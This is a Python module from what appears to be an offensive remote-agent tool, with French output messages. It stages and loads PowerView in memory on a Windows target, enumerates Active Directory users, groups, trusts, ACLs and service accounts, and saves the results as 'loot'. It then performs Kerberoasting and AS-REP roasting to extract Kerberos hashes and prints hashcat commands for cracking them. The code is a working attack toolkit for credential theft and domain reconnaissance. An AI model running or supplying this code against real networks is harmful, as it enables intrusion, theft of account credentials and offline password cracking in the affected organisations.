import json
import os
import sys
import time
from pathlib import Path

from .agent import AgentClient
from .playbook import _loot_dir, _stage_modules_share
from .util import BASE, ensure_dirs, ps_quote as _ps_quote


def _load_powerview_cmd():
    return (
        "$ErrorActionPreference='Continue'; "
        "foreach ($n in @('PowerView.ps1.gz')) { "
        "  $loaded = $false; "
        "  foreach ($base in @("
        "    '\\\\tsclient\\airdp\\tools\\modules',"
        "    '\\\\tsclient\\airdp\\modules',"
        "    (Join-Path $env:TEMP 'airdp\\modules')"
        "  )) { "
        "    $p = Join-Path $base $n; "
        "    if (Test-Path -LiteralPath $p) { "
        "      try { "
        "        $gz = [IO.File]::ReadAllBytes($p); "
        "        $in = New-Object IO.MemoryStream(,$gz); "
        "        $zs = New-Object IO.Compression.GZipStream($in,[IO.Compression.CompressionMode]::Decompress); "
        "        $ms = New-Object IO.MemoryStream; $zs.CopyTo($ms); $zs.Close(); $in.Close(); "
        "        $code = [Text.Encoding]::UTF8.GetString($ms.ToArray()); $ms.Close(); "
        "        . ([ScriptBlock]::Create($code)); $loaded = $true; break "
        "      } catch {} "
        "    } "
        "  }; "
        "  if (-not $loaded) { "
        "    $plain = $n -replace '\\.gz$',''; "
        "    foreach ($base in @("
        "      '\\\\tsclient\\airdp\\tools\\modules',"
        "      '\\\\tsclient\\airdp\\modules'"
        "    )) { "
        "      $p2 = Join-Path $base $plain; "
        "      if (Test-Path -LiteralPath $p2) { "
        "        try { . $p2; $loaded = $true; break } catch {} "
        "      } "
        "    } "
        "  } "
        "}; "
        "if (Get-Command Get-DomainUser -ErrorAction SilentlyContinue) { 'PVLOADED' }"
    )


def _ensure_powerview(client, target):
    _, share = ensure_dirs(target)
    _stage_modules_share(share)
    check = client.exec(
        "Get-Command Get-DomainUser -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name",
        timeout=10.0,
    )
    if "Get-DomainUser" in (check.get("out") or ""):
        return True
    resp = client.exec(_load_powerview_cmd(), timeout=60.0)
    if "PVLOADED" in (resp.get("out") or ""):
        return True
    err = (resp.get("err") or "").strip()
    if err:
        raise RuntimeError(f"PowerView loading failed: {err}")
    return False


def _save_loot(data, prefix, fmt="txt"):
    ts = time.strftime("%Y%m%d_%H%M%S")
    loot = _loot_dir()
    path = loot / f"{prefix}_{ts}.{fmt}"
    if fmt == "json":
        path.write_text(json.dumps(data, indent=2, ensure_ascii=False), encoding="utf-8")
    else:
        path.write_text(data if isinstance(data, str) else str(data), encoding="utf-8")
    return path


def _out_default(s):
    sys.stdout.write(s)
    sys.stdout.flush()


def run_enum(target, modules=None, out=None):
    out = out or _out_default
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")

    if not _ensure_powerview(client, target):
        raise RuntimeError("PowerView unavailable (Invoke-Kerberoast/Get-DomainUser not loaded)")

    if modules is None:
        modules = ["users", "groups", "computers", "trusts", "acls"]

    commands = {
        "users": (
            "Get-DomainUser -Properties samaccountname,displayname,description,memberof,admincount,"
            "serviceprincipalname,lastlogontimestamp,pwdlastset,useraccountcontrol "
            "| Select-Object samaccountname,displayname,description,"
            "@{N='memberof';E={($_.memberof -join ';')}},"
            "admincount,serviceprincipalname,"
            "@{N='lastlogon';E={[datetime]::FromFileTime($_.lastlogontimestamp).ToString('yyyy-MM-dd')}},"
            "@{N='pwdlastset';E={[datetime]::FromFileTime($_.pwdlastset).ToString('yyyy-MM-dd')}},"
            "useraccountcontrol "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "groups": (
            "Get-DomainGroup -Properties samaccountname,description,admincount,member "
            "| Select-Object samaccountname,description,admincount,"
            "@{N='members';E={@($_.member).Count}} "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "computers": (
            "Get-DomainComputer -Properties dnshostname,operatingsystem,operatingsystemversion,"
            "lastlogontimestamp,useraccountcontrol "
            "| Select-Object dnshostname,operatingsystem,operatingsystemversion,"
            "@{N='lastlogon';E={[datetime]::FromFileTime($_.lastlogontimestamp).ToString('yyyy-MM-dd')}},"
            "useraccountcontrol "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "trusts": (
            "Get-DomainTrust | Select-Object SourceName,TargetName,TrustType,TrustDirection,TrustAttributes "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "acls": (
            "Find-InterestingDomainAcl -ResolveGUIDs "
            "| Select-Object -First 100 IdentityReferenceName,ActiveDirectoryRights,ObjectDN,ObjectAceType "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "gpos": (
            "Get-DomainGPO -Properties displayname,gpcfilesyspath,whenchanged "
            "| Select-Object displayname,gpcfilesyspath,whenchanged "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "spns": (
            "Get-DomainUser -SPN "
            "| Select-Object samaccountname,serviceprincipalname,description,admincount "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
    }

    results = {}
    for mod in modules:
        mod = mod.lower().strip()
        if mod not in commands:
            out(f"[!] module inconnu : {mod} (disponibles : {', '.join(commands.keys())})\n")
            continue
        out(f"[*] Enum AD : {mod}...\n")
        resp = client.exec(
            "$ErrorActionPreference='SilentlyContinue'; " + commands[mod],
            timeout=120.0,
        )
        raw = (resp.get("out") or "").strip()
        if not raw:
            out(f"[!] {mod} : aucun résultat\n")
            results[mod] = []
            continue
        try:
            data = json.loads(raw)
            if isinstance(data, dict):
                data = [data]
            results[mod] = data
        except json.JSONDecodeError:
            results[mod] = raw
            data = raw

        if isinstance(data, list):
            out(f"[+] {mod} : {len(data)} résultat(s)\n")
            for item in data[:5]:
                if isinstance(item, dict):
                    name = item.get("samaccountname") or item.get("dnshostname") or item.get("TargetName") or item.get("displayname") or ""
                    out(f"    {name}\n")
            if len(data) > 5:
                out(f"    ... ({len(data) - 5} de plus)\n")
        else:
            out(f"[+] {mod} : résultat brut ({len(raw)} chars)\n")

    if results:
        path = _save_loot(results, "enum_ad", "json")
        out(f"[+] Résultats sauvegardés : {path}\n")
    return results


def run_kerberoast(target, out=None, hashcat_format=True):
    out = out or _out_default
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")

    if not _ensure_powerview(client, target):
        raise RuntimeError("PowerView unavailable")

    out("[*] Kerberoast : extraction des tickets TGS pour les comptes SPN...\n")
    cmd = (
        "$ErrorActionPreference='SilentlyContinue'; "
        "Invoke-Kerberoast -OutputFormat Hashcat "
        "| Select-Object SamAccountName,ServicePrincipalName,Hash "
        "| ForEach-Object { "
        "  Write-Output ('USER: ' + $_.SamAccountName + ' SPN: ' + $_.ServicePrincipalName); "
        "  Write-Output $_.Hash; "
        "  Write-Output '---' "
        "}"
    )
    resp = client.exec(cmd, timeout=120.0, stream_cb=out)
    text = (resp.get("out") or "").strip()

    if not text or "Invoke-Kerberoast" in text:
        out("[!] Invoke-Kerberoast non disponible, tentative avec Get-DomainSPNTicket...\n")
        cmd2 = (
            "$ErrorActionPreference='SilentlyContinue'; "
            "Get-DomainUser -SPN | Get-DomainSPNTicket -OutputFormat Hashcat "
            "| ForEach-Object { "
            "  Write-Output ('USER: ' + $_.SamAccountName + ' SPN: ' + $_.ServicePrincipalName); "
            "  Write-Output $_.Hash; "
            "  Write-Output '---' "
            "}"
        )
        resp = client.exec(cmd2, timeout=120.0, stream_cb=out)
        text = (resp.get("out") or "").strip()

    hashes = []
    users = []
    for line in text.splitlines():
        line = line.strip()
        if line.startswith("USER:"):
            users.append(line)
        elif line.startswith("$krb5tgs$"):
            hashes.append(line)

    if hashes:
        path = _save_loot("\n".join(hashes), "kerberoast_hashes")
        out(f"\n[+] {len(hashes)} hash(es) TGS extraits\n")
        out(f"[+] Hashes sauvegardés : {path}\n")
        out(f"[*] Crack avec hashcat :\n")
        out(f"    hashcat -m 13100 {path} <wordlist>\n")
    else:
        out("[*] Aucun hash Kerberoast extrait (aucun compte SPN trouvé ou erreur)\n")

    return {"hashes": hashes, "users": users, "count": len(hashes)}


def run_asreproast(target, out=None):
    out = out or _out_default
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")

    if not _ensure_powerview(client, target):
        raise RuntimeError("PowerView unavailable")

    out("[*] ASREPRoast : recherche des comptes sans pré-authentification Kerberos...\n")
    cmd = (
        "$ErrorActionPreference='SilentlyContinue'; "
        "$users = Get-DomainUser -PreauthNotRequired -Properties samaccountname,distinguishedname; "
        "if (-not $users) { Write-Output 'NO_USERS_FOUND'; return }; "
        "Write-Output ('FOUND: ' + @($users).Count + ' compte(s)'); "
        "foreach ($u in $users) { "
        "  Write-Output ('USER: ' + $u.samaccountname); "
        "  try { "
        "    $t = Get-DomainSPNTicket -User $u.samaccountname -OutputFormat Hashcat; "
        "    if ($t.Hash) { Write-Output $t.Hash } "
        "    else { Write-Output 'NO_HASH' } "
        "  } catch { Write-Output ('ERROR: ' + $_.Exception.Message) } "
        "  Write-Output '---' "
        "}"
    )
    resp = client.exec(cmd, timeout=120.0, stream_cb=out)
    text = (resp.get("out") or "").strip()

    if "NO_USERS_FOUND" in text:
        out("[*] Aucun compte sans pré-authentification Kerberos trouvé\n")
        return {"hashes": [], "users": [], "count": 0}

    hashes = []
    users = []
    for line in text.splitlines():
        line = line.strip()
        if line.startswith("USER:"):
            users.append(line.split("USER:", 1)[1].strip())
        elif line.startswith("$krb5asrep$"):
            hashes.append(line)

    if hashes:
        path = _save_loot("\n".join(hashes), "asreproast_hashes")
        out(f"\n[+] {len(hashes)} hash(es) AS-REP extraits\n")
        out(f"[+] Hashes sauvegardés : {path}\n")
        out(f"[*] Crack avec hashcat :\n")
        out(f"    hashcat -m 18200 {path} <wordlist>\n")
    else:
        if users:
            out(f"[*] {len(users)} compte(s) sans pré-auth trouvé(s) mais extraction des hashes impossible\n")
        else:
            out("[*] Aucun hash ASREPRoast extrait\n")

    return {"hashes": hashes, "users": users, "count": len(hashes)}
